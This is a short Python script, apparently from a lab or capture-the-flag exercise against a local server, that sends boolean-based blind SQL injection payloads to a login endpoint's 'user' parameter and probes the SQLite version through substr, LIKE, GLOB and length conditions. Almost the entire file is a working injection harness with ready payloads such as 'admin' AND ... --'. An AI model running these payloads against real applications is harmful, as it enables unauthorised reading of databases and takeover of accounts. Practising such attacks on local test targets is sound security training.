import urllib.request
import urllib.parse

def test_user(payload):
    url = "http://127.0.0.1:26787/api/login?user=" + urllib.parse.quote(payload) + "&name=test"
    try:
        with urllib.request.urlopen(url, timeout=5) as r:
            data = r.read().decode()
            return data
    except:
        return None

def is_true(payload):
    r = test_user(payload)
    if r is None:
        return False
    return "' AND" not in r and "' OR" not in r

# Debug: is substr working
p1 = "admin' AND substr(sqlite_version(),1,1)='3--"
print("substr=3:", repr(test_user(p1)), "is_true:", is_true(p1))

p2 = "admin' AND substr(sqlite_version(),1,1)='X--"
print("substr=X:", repr(test_user(p2)), "is_true:", is_true(p2))

# Try using hex comparison via LIKE
p3 = "admin' AND sqlite_version() LIKE '3%'--"
print("LIKE 3%:", repr(test_user(p3)), "is_true:", is_true(p3))

p4 = "admin' AND sqlite_version() LIKE '9%'--"
print("LIKE 9%:", repr(test_user(p4)), "is_true:", is_true(p4))

# Try using GLOB
p5 = "admin' AND sqlite_version() GLOB '3*'--"
print("GLOB 3*:", repr(test_user(p5)), "is_true:", is_true(p5))

# Simple length test - debug
p6 = "admin' AND length(sqlite_version())=6--"
print("len=6:", repr(test_user(p6)), "is_true:", is_true(p6))
p7 = "admin' AND length(sqlite_version())=99--"
print("len=99:", repr(test_user(p7)), "is_true:", is_true(p7))

